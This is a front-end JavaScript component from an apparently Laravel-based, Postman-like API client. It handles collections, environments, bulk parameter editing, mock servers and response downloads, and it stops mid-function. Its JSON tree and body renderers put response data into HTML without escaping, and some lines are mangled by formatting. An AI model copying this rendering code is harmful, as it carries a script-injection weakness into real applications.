// Global toggle function for JSON viewer
window.toggleJson = function (element) {
    const node = element.parentElement;
    const content = node.querySelector('.json-content');
    const close = node.querySelector('.json-close');
    const placeholder = node.querySelector('.json-placeholder');

    if (content.classList.contains('hidden')) {
        // Expand
        content.classList.remove('hidden');
        close.classList.remove('hidden');
        placeholder.classList.add('hidden');
        element.innerText = 'â–¼';
    } else {
        // Collapse
        content.classList.add('hidden');
        close.classList.add('hidden');
        placeholder.classList.remove('hidden');
        element.innerText = 'â–¶';
    }
};

function workspaceApp(workspaceId, appUrl) {
    return {
        workspaceId: workspaceId,
        appUrl: appUrl || window.location.origin,
        activeActivity: 'collections', // 'collections', 'environments', 'history', 'mock-servers'
        activeMainView: 'request', // 'request', 'environment_settings', 'mock-server'

        collections: [],
        environments: [],
        history: [], // Request history logs
        mockServers: [],
        currentMockServer: null,
        currentMockEndpoint: null,
        mockServerSearchQuery: '',

        // Code Snippet State
        showCodeSnippet: false,
        selectedCodeLanguage: 'curl',

        // Sharing State
        showShareModal: false,
        sharingCollection: null,
        shareEmail: '',
        sharePermission: 'view',
        collectionPermissions: [],

        currentRequest: null,
        openRequests: [],
        activeRequestId: null,
        currentEnvironmentId: '', // Selected for execution

        // Sidebar Resizing
        sidebarWidth: 320,
        isResizingSidebar: false,

        // Search
        searchQuery: '',
        currentEnvironment: null,
        editingEnvironment: null,

        // Environment State
        showEnvironmentModal: false,
        showImportEnvironmentModal: false,
        newEnvironmentName: '',
        newEnvironmentIsLocal: false,
        importEnvironmentFile: null,
        importingEnvironment: false,

        showCollectionModal: false,
        showRequestModal: false,
        showImportModal: false,
        importing: false,
        importFile: null,

        // Mock Server Modals
        showMockServerModal: false,
        showMockEndpointModal: false,
        showMockResponseModal: false,
        showMockServerShareModal: false,
        editingMockServer: null,
        editingMockEndpoint: null,
        editingMockResponse: null,
        sharingMockServer: null,
        mockServerPermissions: [],

        newCollectionName: '',
        newRequestName: '',
        newRequestMethod: 'GET',
        targetCollectionId: null,

        // Mock Server Form Data
        newMockServerName: '',
        newMockServerDescription: '',
        newMockServerIsPublic: false,
        newMockEndpointMethod: 'GET',
        newMockEndpointPath: '',
        newMockEndpointName: '',
        newMockEndpointDescription: '',
        newMockResponseName: '',
        newMockResponseStatusCode: 200,
        newMockResponseHeaders: {},
        newMockResponseHeadersList: [],
        newMockResponseBody: '',
        mockResponseBodyPreview: false,
        newMockResponseIsDefault: false,
        newMockResponseConditions: [],
        newMockResponseDelay: 0,
        newMockResponseOrder: 0,
        currentUserId: {{ auth() -> id() }
},

activeTab: 'params',
    isLoading: false,
        response: null,

            // Response Pane
            activeResponseTab: 'body',
                responseBodyView: 'pretty', // 'pretty', 'raw', 'preview'
                    responseHeight: 300,
                        isResizing: false,

                            systemUsers: [],
                                selectionMenu: { show: false, x: 0, y: 0, text: '' },
tabContextMenu: { show: false, x: 0, y: 0, reqId: null },
showCodeSnippet: false,
    selectedCodeLanguage: 'curl',

        // Bulk Edit State
        bulkModeParams: false,
            bulkParamsText: '',
                bulkModeHeaders: false,
                    bulkHeadersText: '',
                        bulkModeBody: false,
                            bulkBodyText: '',

                                toggleBulkParams() {
    this.bulkModeParams = true;
    // Standard Key:Value format works for multiline if the parser handles it
    this.bulkParamsText = this.currentRequest.params_list
        .map(p => {
            const line = `${p.key}:${p.value}`;
            return p.enabled ? line : `//${line}`;
        })
        .join('\n');
},

saveBulkParams() {
    const text = this.bulkParamsText.trim();
    let newList = [];

    // 1. Try pure JSON Parsing
    if (text.startsWith('{') && text.endsWith('}')) {
        try {
            const json = JSON.parse(text);
            if (typeof json === 'object' && json !== null) {
                Object.entries(json).forEach(([key, value]) => {
                    newList.push({
                        key,
                        value: (typeof value === 'object') ? JSON.stringify(value) : String(value),
                        description: '',
                        enabled: true
                    });
                });
                this.currentRequest.params_list = newList;
                this.updateUrlFromParams();
                this.bulkModeParams = false;
                return;
            }
        } catch (e) { }
    }

    // 2. Smart Line Parsing (Handles multiline values)
    const lines = this.bulkParamsText.split('\n');
    let currentKey = null;
    let currentValue = '';
    let currentEnabled = true;

    lines.forEach(line => {
        // Regex to detect new key: start of line, no spaces, characters, then colon
        // Supports //key:value for disabled
        const keyMatch = line.match(/^(\/\/)?\s*([a-zA-Z0-9_\-\.]+)\s*:(.*)/);

        if (keyMatch) {
            // Save previous if exists
            if (currentKey !== null) {
                newList.push({ key: currentKey, value: currentValue.trim(), description: '', enabled: currentEnabled });
            }

            // Start new
            const isComment = !!keyMatch[1];
            currentEnabled = !isComment;
            currentKey = keyMatch[2];
            currentValue = keyMatch[3] || '';
        } else {
            // Append to previous value (continuation)
            if (currentKey !== null) {
                currentValue += '\n' + line;
            } else if (line.trim() !== '') {
                // Content before any key? Treat as raw or ignore
            }
        }
    });

    // Push last
    if (currentKey !== null) {
        newList.push({ key: currentKey, value: currentValue.trim(), description: '', enabled: currentEnabled });
    }

    this.currentRequest.params_list = newList;
    this.updateUrlFromParams();
    this.bulkModeParams = false;
},

toggleBulkHeaders() {
    this.bulkModeHeaders = true;
    this.bulkHeadersText = this.currentRequest.headers_list
        .map(p => {
            const line = `${p.key}:${p.value}`;
            return p.enabled ? line : `//${line}`;
        })
        .join('\n');
},

saveBulkHeaders() {
    const text = this.bulkHeadersText.trim();
    let newList = [];

    // 1. Try JSON Parsing
    if (text.startsWith('{') && text.endsWith('}')) {
        try {
            const json = JSON.parse(text);
            if (typeof json === 'object' && json !== null) {
                Object.entries(json).forEach(([key, value]) => {
                    newList.push({
                        key,
                        value: (typeof value === 'object') ? JSON.stringify(value) : String(value),
                        description: '',
                        enabled: true
                    });
                });
                this.currentRequest.headers_list = newList;
                this.bulkModeHeaders = false;
                return;
            }
        } catch (e) { }
    }

    // 2. Smart Line Parsing
    const lines = this.bulkHeadersText.split('\n');
    let currentKey = null;
    let currentValue = '';
    let currentEnabled = true;

    lines.forEach(line => {
        const keyMatch = line.match(/^(\/\/)?\s*([a-zA-Z0-9_\-\.]+)\s*:(.*)/);

        if (keyMatch) {
            if (currentKey !== null) {
                newList.push({ key: currentKey, value: currentValue.trim(), description: '', enabled: currentEnabled });
            }
            const isComment = !!keyMatch[1];
            currentEnabled = !isComment;
            currentKey = keyMatch[2];
            currentValue = keyMatch[3] || '';
        } else {
            if (currentKey !== null) {
                currentValue += '\n' + line;
            }
        }
    });

    if (currentKey !== null) {
        newList.push({ key: currentKey, value: currentValue.trim(), description: '', enabled: currentEnabled });
    }

    this.currentRequest.headers_list = newList;
    this.bulkModeHeaders = false;
},

toggleBulkBody() {
    this.bulkModeBody = true;
    this.bulkBodyText = this.currentRequest.body_form_data_list
        .map(p => {
            const val = p.type === 'file' && p.file ? (p.file.name || '') : p.value;
            const line = `${p.key}:${val}`;
            return p.enabled ? line : `//${line}`;
        })
        .join('\n');
},

saveBulkBody() {
    const text = this.bulkBodyText.trim();
    let newList = [];

    // 1. Try JSON Parsing
    if (text.startsWith('{') && text.endsWith('}')) {
        try {
            const json = JSON.parse(text);
            if (typeof json === 'object' && json !== null) {
                Object.entries(json).forEach(([key, value]) => {
                    newList.push({
                        key,
                        value: (typeof value === 'object') ? JSON.stringify(value) : String(value),
                        type: 'text',
                        description: '',
                        enabled: true,
                        file: null
                    });
                });
                this.currentRequest.body_form_data_list = newList;
                this.bulkModeBody = false;
                return;
            }
        } catch (e) { }
    }

    // 2. Smart Line Parsing
    const lines = this.bulkBodyText.split('\n');
    let currentKey = null;
    let currentValue = '';
    let currentEnabled = true;

    lines.forEach(line => {
        const keyMatch = line.match(/^(\/\/)?\s*([a-zA-Z0-9_\-\.]+)\s*:(.*)/);

        if (keyMatch) {
            if (currentKey !== null) {
                newList.push({ key: currentKey, value: currentValue.trim(), type: 'text', description: '', enabled: currentEnabled, file: null });
            }
            const isComment = !!keyMatch[1];
            currentEnabled = !isComment;
            currentKey = keyMatch[2];
            currentValue = keyMatch[3] || '';
        } else {
            if (currentKey !== null) {
                currentValue += '\n' + line;
            }
        }
    });

    if (currentKey !== null) {
        newList.push({ key: currentKey, value: currentValue.trim(), type: 'text', description: '', enabled: currentEnabled, file: null });
    }

    this.currentRequest.body_form_data_list = newList;
    this.bulkModeBody = false;
},

init() {
    toastr.success('Workspace App Loaded');
    this.fetchCollections();
    this.fetchSystemUsers();
    this.fetchMockServers();

    this.fetchEnvironments().then(() => {
        // Load from localStorage after environments are loaded
        const savedEnvId = localStorage.getItem('postman_current_env_id');
        if (savedEnvId) {
            const num = parseInt(savedEnvId, 10);
            // Check if the saved ID actually exists in the loaded environments
            // This prevents selecting an ID that no longer exists
            const exists = this.environments.some(e => e.id == savedEnvId);
            if (exists) {
                this.currentEnvironmentId = !isNaN(num) ? num : savedEnvId;
            }
        }

        // Watch for changes
        this.$watch('currentEnvironmentId', (value) => {
            if (value) {
                localStorage.setItem('postman_current_env_id', value);
            } else {
                localStorage.removeItem('postman_current_env_id');
            }
        });

        this.$watch('activeRequestId', (value) => {
            if (value) {
                localStorage.setItem('postman_active_request_id', value);
            } else {
                localStorage.removeItem('postman_active_request_id');
            }
        });

        this.$watch('activeTab', (value) => {
            if (value) {
                localStorage.setItem('postman_active_tab', value);
            }
        });

        // Watch for history tab activation
        this.$watch('activeActivity', (value) => {
            if (value === 'history') {
                this.fetchHistory();
            }
        });
    });

    // Restore active request after collections are loaded

    this.fetchCollections().then(() => {
        const savedReqId = localStorage.getItem('postman_active_request_id');
        const savedTab = localStorage.getItem('postman_active_tab');

        if (savedTab) {
            this.activeTab = savedTab;
        }

        if (savedReqId) {
            this.expandTreeToRequest(savedReqId, true);
        }
    });

    // Global click listener to hide menu if clicked outside (handled by @click.away on element, but good to have backup if needed)
},

handleContextMenu(e) {
    const selection = window.getSelection();
    const text = selection.toString().trim();

    // Only show if text is selected
    if (text && text.length > 0) {
        // Prevent default context menu only if we have a selection
        e.preventDefault();

        // Calculate position to keep within viewport
        const menuHeight = 300; // Approx max height
        let y = e.clientY;
        if (y + menuHeight > window.innerHeight) {
            y = Math.max(0, y - menuHeight);
        }

        this.selectionMenu.show = true;
        this.selectionMenu.x = e.clientX;
        this.selectionMenu.y = y;
        this.selectionMenu.text = text;
    } else {
        // If no text selected, hide our menu (and let default context menu show)
        this.selectionMenu.show = false;
    }
},

setVariableFromSelection(variable) {
    if (!variable || !this.selectionMenu.text) return;

    // Optimistic update
    const originalValue = variable.value;
    variable.value = this.selectionMenu.text;

    axios.put(`/api/variables/${variable.id}`, {
        value: this.selectionMenu.text
    }).then(() => {
        toastr.success(`Set ${variable.key} to "${this.selectionMenu.text}"`);
        this.selectionMenu.show = false;
        window.getSelection().removeAllRanges();
    }).catch(err => {
        variable.value = originalValue; // Revert
        console.error(err);
        toastr.error('Failed to update variable: ' + (err.response?.data?.message || err.message));
    });
},

createVariableFromSelection() {
    if (!this.selectionMenu.text) return;

    if (!this.currentEnvironmentId) {
        toastr.error('Please select an environment first');
        return;
    }

    const key = prompt("Enter variable name:");
    if (!key) return;

    const env = this.environments.find(e => e.id == this.currentEnvironmentId);
    if (!env) {
        toastr.error('Environment not found');
        return;
    }

    axios.post('/api/variables', {
        environment_id: env.id,
        key: key,
        value: this.selectionMenu.text,
        is_secret: false
    }).then(res => {
        if (!env.variables) env.variables = [];
        env.variables.push(res.data);
        toastr.success(`Created variable ${key}`);
        this.selectionMenu.show = false;
        window.getSelection().removeAllRanges();
    }).catch(err => {
        toastr.error(err.response?.data?.message || 'Error creating variable');
    });
},

fetchSystemUsers() {
    axios.get('/api/users')
        .then(res => {
            this.systemUsers = res.data;
        });
},

                get isResponseFile() {
    if (!this.response || !this.response.response_headers) return false;
    const headers = this.response.response_headers;
    const dispositionKey = Object.keys(headers).find(k => k.toLowerCase() === 'content-disposition');
    if (dispositionKey && headers[dispositionKey].toLowerCase().includes('attachment')) return true;

    const typeKey = Object.keys(headers).find(k => k.toLowerCase() === 'content-type');
    if (!typeKey) return false;
    const type = headers[typeKey].toLowerCase();

    const fileTypes = [
        'application/pdf', 'application/zip', 'application/octet-stream',
        'image/', 'audio/', 'video/', 'application/vnd', 'text/csv'
    ];
    return fileTypes.some(t => type.includes(t));
},

                async saveResponseAsFile() {
    if (!this.response) return;

    let filename = null;
    const headers = this.response.response_headers;

    // 1. Try Content-Disposition Header
    const dispositionKey = Object.keys(headers).find(k => k.toLowerCase() === 'content-disposition');
    if (dispositionKey) {
        const disposition = headers[dispositionKey];
        // Try filename* (UTF-8)
        let match = disposition.match(/filename\*=UTF-8''([^;]+)/i);
        if (match) {
            filename = decodeURIComponent(match[1]);
        } else {
            // Try quoted filename
            match = disposition.match(/filename="([^"]+)"/i);
            if (match) {
                filename = match[1];
            } else {
                // Try unquoted filename
                match = disposition.match(/filename=([^;]+)/i);
                if (match) {
                    filename = match[1].trim();
                }
            }
        }
    }

    // 2. Try URL path if no filename from header
    if (!filename && this.currentRequest && this.currentRequest.url) {
        try {
            // Create a dummy base if URL is relative, though it should be absolute
            const urlObj = new URL(this.currentRequest.url, 'http://localhost');
            const pathname = urlObj.pathname;
            const lastSegment = pathname.split('/').pop();
            if (lastSegment && lastSegment.includes('.')) {
                filename = lastSegment;
            }
        } catch (e) {
            console.warn('Failed to parse URL for filename', e);
        }
    }

    // 3. Fallback: Default name + Extension Guessing
    if (!filename) {
        filename = 'response';
        const typeKey = Object.keys(headers).find(k => k.toLowerCase() === 'content-type');
        if (typeKey) {
            const type = headers[typeKey].toLowerCase().split(';')[0].trim();
            const mimeMap = {
                'application/json': '.json',
                'text/html': '.html',
                'text/xml': '.xml',
                'application/xml': '.xml',
                'text/plain': '.txt',
                'text/csv': '.csv',
                'application/pdf': '.pdf',
                'image/png': '.png',
                'image/jpeg': '.jpg',
                'image/gif': '.gif',
                'image/svg+xml': '.svg',
                'application/zip': '.zip',
                'application/x-zip-compressed': '.zip',
                'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet': '.xlsx',
                'application/vnd.ms-excel': '.xls',
                'application/vnd.openxmlformats-officedocument.wordprocessingml.document': '.docx',
                'application/msword': '.doc',
                'application/octet-stream': '.bin'
            };
            if (mimeMap[type]) filename += mimeMap[type];
            else filename += '.txt'; // Ultimate fallback
        }
    }

    const blob = new Blob([this.response.raw_body || this.response.response_body], { type: 'application/octet-stream' });

    // Try Native File System API (Chrome/Edge)
    if (window.showSaveFilePicker) {
        try {
            const handle = await window.showSaveFilePicker({
                suggestedName: filename
            });
            const writable = await handle.createWritable();
            await writable.write(blob);
            await writable.close();
            return;
        } catch (err) {
            if (err.name === 'AbortError') return; // User cancelled
            console.error('File save picker failed, falling back to download', err);
        }
    }

    // Fallback: Anchor tag download
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
},

renderJsonTree(data) {
    if (!data) return '<span class="text-gray-500">No Data</span>';
    try {
        if (typeof data === 'string') {
            try {
                data = JSON.parse(data);
            } catch (e) {
                return `<span class="text-green-400">"${data}"</span>`;
            }
        }
        return this.buildTree(data);
    } catch (e) {
        return '<span class="text-red-500">Error parsing JSON</span>';
    }
},

buildTree(data) {
    if (data === null) return '<span class="text-red-400">null</span>';
    if (typeof data === 'boolean') return `<span class="text-blue-400">${data}</span>`;
    if (typeof data === 'number') return `<span class="text-yellow-400">${data}</span>`;
    if (typeof data === 'string') return `<span class="text-green-400">"${data}"</span>`;

    if (Array.isArray(data) || typeof data === 'object') {
        const isArray = Array.isArray(data);
        const isEmpty = isArray ? data.length === 0 : Object.keys(data).length === 0;
        const openChar = isArray ? '[' : '{';
        const closeChar = isArray ? ']' : '}';

        if (isEmpty) {
            return `<span class="text-gray-400">${openChar}${closeChar}</span>`;
        }

        let html = `<div class="json-node inline-block align-top">`;
        html += `<span class="cursor-pointer text-gray-500 mr-1 hover:text-white select-none" onclick="toggleJson(this)">â–¼</span>`;
        html += `<span class="text-gray-400">${openChar}</span>`;

        html += `<div class="json-content ml-4 border-l border-gray-700 pl-2">`;

        const keys = Object.keys(data);
        keys.forEach((key, index) => {
            html += `<div class="json-row">`;
            if (!isArray) {
                html += `<span class="text-purple-400 mr-1">"${key}":</span>`;
            }
            html += this.buildTree(data[key]);
            if (index < keys.length - 1) {
                html += `<span class="text-gray-400">,</span>`;
            }
            html += `</div>`;
        });

        html += `</div>`;
        html += `<span class="text-gray-400 json-close">${closeChar}</span>`;
        html += `<span class="text-gray-500 json-placeholder hidden">... ${closeChar} <span class="text-gray-600 text-xs ml-2">// ${keys.length} items</span></span>`;
        html += `</div>`;
        return html;
    }
    return '';
},

highlightBody(content) {
    if (!content) return '';
    // Try JSON
    try {
        const json = JSON.parse(content);
        const formatted = JSON.stringify(json, null, 2);
        return Prism.highlight(formatted, Prism.languages.json, 'json');
    } catch (e) {
        // Not JSON. Check for HTML
        if (typeof content === 'string' && content.trim().startsWith('<')) {
            // Use Prism markup/html if available, otherwise simple escape
            if (Prism.languages.markup) {
                return Prism.highlight(content, Prism.languages.markup, 'html');
            }
            return content.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
        }
        return content;
    }
},

detectContentType(content, headers) {
    // Check headers first
    if (headers) {
        const contentTypeKey = Object.keys(headers).find(key => key.toLowerCase() === 'content-type');
        if (contentTypeKey) {
            const contentType = headers[contentTypeKey].toLowerCase();
            if (contentType.includes('html')) return 'HTML';
            if (contentType.includes('json')) return 'JSON';
            if (contentType.includes('xml')) return 'XML';
        }
    }

    // Fallback to content sniffing
    if (!content) return 'Text';
    try {
        JSON.parse(content);
        return 'JSON';
    } catch (e) {
        if (typeof content === 'string' && content.trim().startsWith('<')) {
            return 'HTML';
        }
        return 'Text';
    }
},

exportCollection(collection) {
    const baseUrl = '{{ config("app.url") }}';
    window.location.href = `${baseUrl}/api/collections/${collection.id}/export`;
},

fetchCollections() {
    return axios.get(`/api/workspaces/${this.workspaceId}/collections`)
        .then(res => {
            this.collections = this.prepareCollections(res.data);
        });
},

prepareCollections(collections) {
    return collections.map(c => ({
        ...c,
        expanded: false,
        dragOver: false,
        all_children: c.all_children ? this.prepareCollections(c.all_children) : []
    }));
},

// Mock Server Methods
fetchMockServers() {
    return axios.get(`/api/workspaces/${this.workspaceId}/mock-servers`)
        .then(res => {
            this.mockServers = res.data.map(s => ({
                ...s,
                expanded: false,
                isRenaming: false
            }));
        })
        .catch(err => {
            console.error('Error fetching mock servers:', err);
        });
},

selectMockServer(server) {
    if (!server.expanded) {
        // Fetch full details with endpoints
        axios.get(`/api/workspaces/${this.workspaceId}/mock-servers/${server.id}`)
            .then(res => {
                const fullServer = res.data;
                Object.assign(server, {
                    ...fullServer,
                    expanded: true,
                    endpoints: fullServer.endpoints || []
                });
                this.currentMockServer = server;
                this.activeMainView = 'mock-server';
            });
    } else {
        server.expanded = false;
        if (this.currentMockServer?.id === server.id) {
            this.currentMockServer = null;
            this.currentMockEndpoint = null;
            this.activeMainView = 'request';
        }
    }
},

selectMockEndpoint(server, endpoint) {
    axios.get(`/api/mock-servers/${server.id}/endpoints/${endpoint.id}`)
        .then(res => {
            this.currentMockEndpoint = res.data;
            this.currentMockServer = server;
            this.activeMainView = 'mock-server';
        });
},

canEditMockServer(server) {
    return server.user_id === this.currentUserId ||
        (server.permissions && server.permissions.some(p => p.permission === 'edit' && p.user_id === this.currentUserId));
},

openMockServerModal(server = null) {
    this.editingMockServer = server;
    if (server) {
        this.newMockServerName = server.name;
        this.newMockServerDescription = server.description || '';
        this.newMockServerIsPublic = server.is_public || false;
    } else {
        this.newMockServerName = '';
        this.newMockServerDescription = '';
        this.newMockServerIsPublic = false;
    }
    this.showMockServerModal = true;
},

submitMockServer() {
    if (!this.newMockServerName) return;

    const payload = {
        name: this.newMockServerName,
        description: this.newMockServerDescription,
        is_public: this.newMockServerIsPublic
    };

    const promise = this.editingMockServer
        ? axios.put(`/api/workspaces/${this.workspaceId}/mock-servers/${this.editingMockServer.id}`, payload)
        : axios.post(`/api/workspaces/${this.workspaceId}/mock-servers`, payload);

    promise.then(() => {
        this.fetchMockServers();
        this.showMockServerModal = false;
        this.editingMockServer = null;
        toastr.success(this.editingMockServer ? 'Mock server updated' : 'Mock server created');
    })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error saving mock server');
        });
},

startRenamingMockServer(server) {
    server.isRenaming = true;
    server.newName = server.name;
    this.$nextTick(() => {
        const el = document.getElementById(`rename-mock-server-${server.id}`);
        if (el) el.focus();
    });
},

saveRenamedMockServer(server) {
    if (!server.newName || server.newName === server.name) {
        server.isRenaming = false;
        return;
    }

    axios.put(`/api/workspaces/${this.workspaceId}/mock-servers/${server.id}`, { name: server.newName })
        .then(() => {
            server.name = server.newName;
            server.isRenaming = false;
            if (this.currentMockServer?.id === server.id) {
                this.currentMockServer.name = server.newName;
            }
            toastr.success('Mock server renamed');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error renaming mock server');
        });
},

deleteMockServer(server) {
    if (!confirm('Delete mock server? This will delete all endpoints and responses.')) return;

    axios.delete(`/api/workspaces/${this.workspaceId}/mock-servers/${server.id}`)
        .then(() => {
            this.mockServers = this.mockServers.filter(s => s.id !== server.id);
            if (this.currentMockServer?.id === server.id) {
                this.currentMockServer = null;
                this.currentMockEndpoint = null;
                this.activeMainView = 'request';
            }
            toastr.success('Mock server deleted');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error deleting mock server');
        });
},

openMockEndpointModal(server, endpoint = null) {
    if (!server) {
        toastr.error('Server not found');
        return;
    }
    this.editingMockEndpoint = endpoint || null;
    this.editingMockServer = server;
    if (endpoint) {
        this.newMockEndpointMethod = endpoint.method;
        this.newMockEndpointPath = endpoint.path;
        this.newMockEndpointName = endpoint.name;
        this.newMockEndpointDescription = endpoint.description || '';
    } else {
        this.newMockEndpointMethod = 'GET';
        this.newMockEndpointPath = '';
        this.newMockEndpointName = '';
        this.newMockEndpointDescription = '';
    }
    this.showMockEndpointModal = true;
},

submitMockEndpoint() {
    if (!this.newMockEndpointPath || !this.newMockEndpointName) {
        toastr.error('Path and name are required');
        return;
    }

    if (!this.editingMockServer || !this.editingMockServer.id) {
        toastr.error('Mock server not selected');
        return;
    }

    const payload = {
        method: this.newMockEndpointMethod,
        path: this.newMockEndpointPath.startsWith('/') ? this.newMockEndpointPath : '/' + this.newMockEndpointPath,
        name: this.newMockEndpointName,
        description: this.newMockEndpointDescription
    };

    const isEditing = !!this.editingMockEndpoint;
    const serverId = this.editingMockServer.id;

    const promise = isEditing
        ? axios.put(`/api/mock-servers/${serverId}/endpoints/${this.editingMockEndpoint.id}`, payload)
        : axios.post(`/api/mock-servers/${serverId}/endpoints`, payload);

    promise.then(() => {
        this.fetchMockServers();
        if (this.currentMockServer?.id === serverId) {
            this.selectMockServer(this.currentMockServer);
        }
        this.showMockEndpointModal = false;
        this.editingMockEndpoint = null;
        this.editingMockServer = null;
        toastr.success(isEditing ? 'Endpoint updated' : 'Endpoint created');
    })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error saving endpoint');
        });
},

deleteMockEndpoint(server, endpoint) {
    if (!confirm('Delete endpoint? This will delete all responses.')) return;

    axios.delete(`/api/mock-servers/${server.id}/endpoints/${endpoint.id}`)
        .then(() => {
            if (server.endpoints) {
                server.endpoints = server.endpoints.filter(e => e.id !== endpoint.id);
            }
            if (this.currentMockEndpoint?.id === endpoint.id) {
                this.currentMockEndpoint = null;
            }
            toastr.success('Endpoint deleted');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error deleting endpoint');
        });
},

openMockResponseModal(server, endpoint, response = null) {
    if (!server || !endpoint) {
        toastr.error('Server or endpoint not found');
        return;
    }
    this.editingMockResponse = response || null;
    this.editingMockServer = server;
    this.editingMockEndpoint = endpoint;
    if (response) {
        this.newMockResponseName = response.name;
        this.newMockResponseStatusCode = response.status_code;
        this.newMockResponseHeaders = response.headers || {};
        const headersList = this.objToKeyValueList(response.headers || {});
        this.newMockResponseHeadersList = headersList.length > 0 ? headersList : [{ key: '', value: '' }];
        this.newMockResponseBody = response.body || '';
        this.newMockResponseIsDefault = response.is_default || false;
        this.newMockResponseConditions = response.conditions || [];
        this.newMockResponseDelay = response.delay || 0;
        this.newMockResponseOrder = response.order || 0;
    } else {
        this.newMockResponseName = '';
        this.newMockResponseStatusCode = 200;
        this.newMockResponseHeaders = {};
        this.newMockResponseHeadersList = [{ key: 'Content-Type', value: 'application/json' }];
        this.newMockResponseBody = '';
        this.newMockResponseIsDefault = false;
        this.newMockResponseConditions = [];
        this.newMockResponseDelay = 0;
        this.newMockResponseOrder = 0;
    }
    this.showMockResponseModal = true;
},

submitMockResponse() {
    if (!this.newMockResponseName) {
        toastr.error('Response name is required');
        return;
    }

    if (!this.editingMockServer || !this.editingMockServer.id || !this.editingMockEndpoint || !this.editingMockEndpoint.id) {
        toastr.error('Server or endpoint not selected');
        return;
    }

    // Convert headers list to object (filter out empty keys)
    const headersObj = {};
    this.newMockResponseHeadersList.forEach(header => {
        const key = header.key ? header.key.trim() : '';
        if (key) {
            headersObj[key] = header.value || '';
        }
    });

    const payload = {
        name: this.newMockResponseName,
        status_code: this.newMockResponseStatusCode,
        headers: headersObj,
        body: this.newMockResponseBody,
        is_default: this.newMockResponseIsDefault,
        conditions: this.newMockResponseConditions,
        delay: this.newMockResponseDelay,
        order: this.newMockResponseOrder
    };

    const isEditing = !!this.editingMockResponse;
    const serverId = this.editingMockServer.id;
    const endpointId = this.editingMockEndpoint.id;

    const promise = isEditing
        ? axios.put(`/api/mock-servers/${serverId}/endpoints/${endpointId}/responses/${this.editingMockResponse.id}`, payload)
        : axios.post(`/api/mock-servers/${serverId}/endpoints/${endpointId}/responses`, payload);

    promise.then(() => {
        if (this.currentMockEndpoint && this.currentMockEndpoint.id === endpointId) {
            axios.get(`/api/mock-servers/${serverId}/endpoints/${endpointId}`)
                .then(res => {
                    this.currentMockEndpoint = res.data;
                });
        }
        this.showMockResponseModal = false;
        this.editingMockResponse = null;
        this.editingMockEndpoint = null;
        this.editingMockServer = null;
        toastr.success(isEditing ? 'Response updated' : 'Response created');
    })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error saving response');
        });
},

deleteMockResponse(server, endpoint, response) {
    if (!confirm('Delete response?')) return;

    axios.delete(`/api/mock-servers/${server.id}/endpoints/${endpoint.id}/responses/${response.id}`)
        .then(() => {
            if (endpoint.responses) {
                endpoint.responses = endpoint.responses.filter(r => r.id !== response.id);
            }
            if (this.currentMockEndpoint?.id === endpoint.id) {
                axios.get(`/api/mock-servers/${server.id}/endpoints/${endpoint.id}`)
                    .then(res => {
                        this.currentMockEndpoint = res.data;
                    });
            }
            toastr.success('Response deleted');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error deleting response');
        });
},

addMockResponseHeader() {
    this.newMockResponseHeadersList.push({ key: '', value: '' });
},

removeMockResponseHeader(index) {
    this.newMockResponseHeadersList.splice(index, 1);
},

formatMockResponseBody(textarea) {
    try {
        const parsed = JSON.parse(textarea.value);
        const formatted = JSON.stringify(parsed, null, 2);
        textarea.value = formatted;
        this.newMockResponseBody = formatted;
    } catch (e) {
        // Invalid JSON, keep as is
    }
},

addMockResponseCondition() {
    this.newMockResponseConditions.push({
        target: 'query',
        key: '',
        operator: '=',
        value: ''
    });
},

removeMockResponseCondition(index) {
    this.newMockResponseConditions.splice(index, 1);
},

openMockServerShareModal(server) {
    this.sharingMockServer = server;
    this.shareEmail = '';
    this.sharePermission = 'view';
    axios.get(`/api/mock-servers/${server.id}/permissions`)
        .then(res => {
            this.mockServerPermissions = res.data;
        })
        .catch(err => {
            console.error('Error fetching permissions:', err);
            this.mockServerPermissions = [];
        });
    this.showMockServerShareModal = true;
},

shareMockServer() {
    if (!this.shareEmail) {
        toastr.error('Email is required');
        return;
    }

    axios.post(`/api/mock-servers/${this.sharingMockServer.id}/permissions`, {
        email: this.shareEmail,
        permission: this.sharePermission
    })
        .then(() => {
            this.openMockServerShareModal(this.sharingMockServer);
            toastr.success('Mock server shared');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error sharing mock server');
        });
},

revokeMockServerPermission(permission) {
    axios.delete(`/api/mock-servers/${this.sharingMockServer.id}/permissions/${permission.id}`)
        .then(() => {
            this.openMockServerShareModal(this.sharingMockServer);
            toastr.success('Permission revoked');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error revoking permission');
        });
},

getMockServerUrl(server) {
    return `${this.appUrl}/api/mock/${server.uuid}`;
},

fetchEnvironments() {
    return axios.get(`/api/environments`)
        .then(res => {
            this.environments = res.data;

            // Load Local Environments
            try {
                const localEnvs = JSON.parse(localStorage.getItem('postman_local_environments') || '[]');
                if (Array.isArray(localEnvs)) {
                    this.environments = [...this.environments, ...localEnvs];
                }
            } catch (e) {
                console.error('Error loading local environments', e);
            }
        });
},

createEnvironment() {
    this.newEnvironmentName = '';
    this.newEnvironmentIsLocal = false;
    this.editingEnvironment = null; // Ensure we are in create mode
    this.showEnvironmentModal = true;
},

editEnvironment(env) {
    this.newEnvironmentName = env.name;
    this.newEnvironmentIsLocal = !!env.is_local;
    this.editingEnvironment = env;
    this.showEnvironmentModal = true;
},

submitEnvironment() {
    if (!this.newEnvironmentName) {
        toastr.error('Name is required');
        return;
    }

    if (this.editingEnvironment) {
        // Update Existing
        if (this.editingEnvironment.is_local) {
            // Local Update
            this.editingEnvironment.name = this.newEnvironmentName;
            // Note: We don't allow changing is_local status after creation to avoid complexity
            this.saveLocalEnvironments();
            toastr.success('Local Environment updated');
        } else {
            // Server Update
            axios.put(`/api/environments/${this.editingEnvironment.id}`, { name: this.newEnvironmentName })
                .then(res => {
